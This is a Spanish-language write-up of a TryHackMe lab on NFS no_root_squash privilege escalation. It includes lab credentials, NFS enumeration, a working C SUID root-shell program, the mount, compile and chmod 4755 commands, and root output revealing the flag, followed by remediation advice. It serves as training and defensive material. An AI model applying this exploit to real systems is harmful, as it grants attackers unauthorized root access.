# Informe de Práctica — Escalada de Privilegios vía NFS `no_root_squash`

**Fecha:** 2026-12-06
**Objetivo:** Laboratorio TryHackMe — vector NFS (`no_root_squash`)
**IP:** 10.66.155.98
**Credenciales:** `karen` / `Password1` (usuario de bajo privilegio)
**Alcance:** laboratorio autorizado de TryHackMe
**Metodología:** Política 2 (recon → usuarios → explotación → post → informe)
**Resultado:** ✅ Flag obtenida — `THM-89384012`

**Herramientas usadas:** `ssh`, `sshpass`, `ping`, `showmount`, `mount`, `umount`,
`cat`, `find`, `ls`, `gcc -static`, `chmod`, `cp`, `id`.

---

## 1. Resumen ejecutivo

El servidor NFS del objetivo exporta **3 comparticiones** a cualquier host (`*`) y
**las 3 tienen `no_root_squash`** activado, además de `rw`. Esto anula la protección
por defecto de NFS (que convierte al `root` del cliente en `nfsnobody`), de modo que
un atacante local puede **crear binarios con bit SUID root** desde su propia máquina
y ejecutarlos en el objetivo.

**Niveles de riesgo encontrados:**

| # | Hallazgo | Riesgo |
|---|----------|--------|
| 1 | `no_root_squash` en las 3 shares + acceso desde cualquier host (`*`) | **Crítico** |
| 2 | Shares montables sin autenticación (`showmount -e` sin credenciales) | **Alto** |
| 3 | `/etc/exports` legible por usuarios sin privilegios | **Medio** |
| 4 | Share `/home/backup` exportado (posible fuga de datos de respaldo) | **Medio** |

Resultado: **escala directa de `karen` (uid 1001) a `root` (uid 0)** sin explotar
ninguna vulnerabilidad de software — solo mala configuración.

---

## 2. Fase 1 — Reconocimiento

**Herramientas:** `ping`, `ssh`, `sshpass`

```bash
ping -c 1 10.66.155.98          # responde, ttl=62
sshpass -p 'Password1' ssh karen@10.66.155.98
```

```bash
id
# uid=1001(karen) gid=1001(karen) groups=1001(karen)
```

Usuario de bajo privilegio confirmado. El directorio `/home/karen` no existe
(`Could not chdir to home directory`).

---

## 3. Fase 2 — Enumeración de shares NFS

**Herramientas:** `showmount`, `cat`

Desde el atacante:

```bash
showmount -e 10.66.155.98
```

```
Export list for 10.66.155.98:
/home/ubuntu/sharedfolder *
/tmp                      *
/home/backup              *
```

→ **3 shares montables**, todos exportados a `*` (cualquier host).

Desde la víctima:

```bash
cat /etc/exports
```

```
/home/backup *(rw,sync,insecure,no_root_squash,no_subtree_check)
/tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)
/home/ubuntu/sharedfolder *(rw,sync,insecure,no_root_squash,no_subtree_check)
```

→ **3 de 3 con `no_root_squash`.**

Localización del flag:

```bash
find / -name "flag7*" 2>/dev/null
# /home/matt/flag7.txt      (no legible por karen)
```

---

## 4. Fase 3 — Explotación

**Herramientas:** `mount`, `gcc -static`, `chmod`, `ssh`

### Mecanismo

Por defecto NFS aplica *root squash*: convierte al `root` del cliente en
`nfsnobody` y elimina el bit SUID. Con `no_root_squash` esa conversión **no se
aplica**, por lo que un `root` del cliente es `root` en el servidor y puede crear
archivos SUID root.

### Paso 1 — Montar el share

```bash
sudo mkdir -p /tmp/opencode/nfs
sudo mount -t nfs -o vers=3,nolock \
    10.66.155.98:/home/ubuntu/sharedfolder /tmp/opencode/nfs
touch /tmp/opencode/nfs/testwrite    # escritura OK
```

### Paso 2 — Binario SUID

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char **argv) {
    setuid(0);
    setgid(0);
    if (argc > 1) execv("/bin/sh", argv);
    system("/bin/sh");
    return 0;
}
```

### Paso 3 — Compilar y subir

```bash
gcc -static -o nfsshell nfs.c
sudo cp nfs.c   /tmp/opencode/nfs/nfs.c
sudo cp nfsshell /tmp/opencode/nfs/nfs
sudo chmod 4755 /tmp/opencode/nfs/nfs /tmp/opencode/nfs/nfs.c
```

### Paso 4 — Ejecutar en la víctima

```bash
/home/ubuntu/sharedfolder/nfs -c "id; cat /home/matt/flag7.txt"
```

**Salida:**

```
uid=0(root) gid=0(root) groups=0(root),1001(karen)
THM-89384012
```

Los archivos aparecen directamente en la víctima (se trabajó sobre el share
montado, sin necesidad de transferencia).

---

## 5. Fase 4 — Post-explotación

- Verificación: `id` → **`uid=0(root) gid=0(root)`**.
- Flag leída: `THM-89384012`.
- Limpieza: eliminación de `nfs` y `nfs.c` del share y `umount` local.

---

## 6. Resultado

| Pregunta | Respuesta |
|---|---|
| ¿Cuántas shares montables? | **3** |
| ¿Cuántas con `no_root_squash`? | **3** |
| Shell root | ✅ `uid=0(root)` |
| ¿Contenido de `flag7.txt`? | **`THM-89384012`** |

---

## 7. Hallazgos y riesgo

| Hallazgo | Riesgo |
|---|---|
| `no_root_squash` en las 3 shares | **Crítico** → escalada directa a root |
| Exportado a `*` sin restricción de IP | **Alto** → cualquiera en la red puede montar |
| `rw` + `insecure` | **Alto** → escritura sin validación de cliente |
| `/etc/exports` legible por todos | **Medio** → facilita el descubrimiento |
| `/home/backup` exportado | **Medio** → posible fuga de respaldos |

---

## 8. Recomendaciones

1. **Eliminar `no_root_squash`** de todas las shares; usar `root_squash` (default).
2. **Restringir el acceso por IP**: sustituir `*` por la red de clientes autorizada
   (p. ej. `10.0.0.0/8(rw,sync,root_squash,no_subtree_check)`).
3. **Deshabilitar `insecure`** si no hay clientes que lo requieran.
4. **Compartir solo lo necesario**: evitar exportar `/tmp` y `/home/backup`.
5. **Proteger `/etc/exports`** con permisos `600` y propietario `root`.
6. **Auditoría periódica**: `showmount -e <host>` y revisión de `/etc/exports`.
7. Monitorear la creación de archivos SUID fuera de rutas del sistema.

---

## 9. Lecciones aprendidas

- `showmount -e` + `cat /etc/exports` = enumeración NFS rápida; el segundo es
  legible por cualquier usuario local.
- **`gcc -static` obligatorio** al compilar desde una distro con glibc más nueva
  que la víctima: el primer intento falló con
  `GLIBC_2.34 not found` (Kali glibc 2.34 vs Ubuntu 20.04 glibc 2.31).
- Si el directorio de mount se llama `nfs`, `gcc -o nfs` da *"Is a directory"* →
  usar otro nombre.
- La víctima no tiene `gcc` (sí `python3` y `perl`) → alternativa al binario estático.
- No hace falta transferir archivos: trabajar sobre el share montado los deja ya
  en el objetivo.
- `chmod 4755` sobre el mount local se refleja al instante en el servidor.

**Writeup:** `intermedio/NFS no_root_squash - Tryhackme.md`
**Cheatsheet:** `Comando Rapido/NFS.md`
